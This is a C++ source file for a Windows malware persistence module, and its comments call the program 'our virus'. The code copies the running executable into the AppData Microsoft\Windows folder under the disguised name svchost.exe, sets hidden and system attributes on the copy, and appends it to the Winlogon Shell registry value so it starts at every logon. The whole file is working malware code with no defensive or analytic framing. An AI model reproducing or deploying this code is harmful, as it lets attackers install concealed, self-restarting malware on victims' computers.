#include "persistence.h"
#include <windows.h>
#include <shlobj.h>
#include <string>
#include <fstream>

void SetPersistence() {
    wchar_t path[MAX_PATH];
    GetModuleFileNameW(NULL, path, MAX_PATH);

    // 1. Copy to AppData for stealth
    wchar_t appDataPath[MAX_PATH];
    std::wstring targetPath = L"";
    
    if (SUCCEEDED(SHGetFolderPathW(NULL, CSIDL_APPDATA, NULL, 0, appDataPath))) {
        std::wstring targetDir = std::wstring(appDataPath) + L"\\Microsoft\\Windows";
        targetPath = targetDir + L"\\svchost.exe";
        
        CreateDirectoryW(targetDir.c_str(), NULL);
        // Jodi already na thake tobe copy korbe
        CopyFileW(path, targetPath.c_str(), FALSE);
        SetFileAttributesW(targetPath.c_str(), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
    }

    // 2. Winlogon Shell Hijacking (Stealth) - Using Hidden Path
    HKEY hKey;
    const wchar_t* keyPath = L"Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon";
    
    if (RegOpenKeyExW(HKEY_CURRENT_USER, keyPath, 0, KEY_READ | KEY_WRITE, &hKey) == ERROR_SUCCESS) {
        wchar_t shellPath[1024];
        DWORD size = sizeof(shellPath);
        DWORD type = 0;
        
        if (RegQueryValueExW(hKey, L"Shell", NULL, &type, (LPBYTE)shellPath, &size) == ERROR_SUCCESS) {
            std::wstring currentShell(shellPath);
            
            // Check if our virus is already injected
            if (currentShell.find(targetPath) == std::wstring::npos) {
                // Ensure explorer.exe is at the beginning
                if (currentShell.find(L"explorer.exe") == std::wstring::npos) {
                    currentShell = L"explorer.exe, " + currentShell;
                }
                std::wstring newShell = currentShell + L", \"" + targetPath + L"\"";
                RegSetValueExW(hKey, L"Shell", 0, REG_SZ, (const BYTE*)newShell.c_str(), (DWORD)((newShell.length() + 1) * sizeof(wchar_t)));
            }
        } else {
            std::wstring newShell = L"explorer.exe, \"" + targetPath + L"\"";
            RegSetValueExW(hKey, L"Shell", 0, REG_SZ, (const BYTE*)newShell.c_str(), (DWORD)((newShell.length() + 1) * sizeof(wchar_t)));
        }
        RegCloseKey(hKey);
    }
}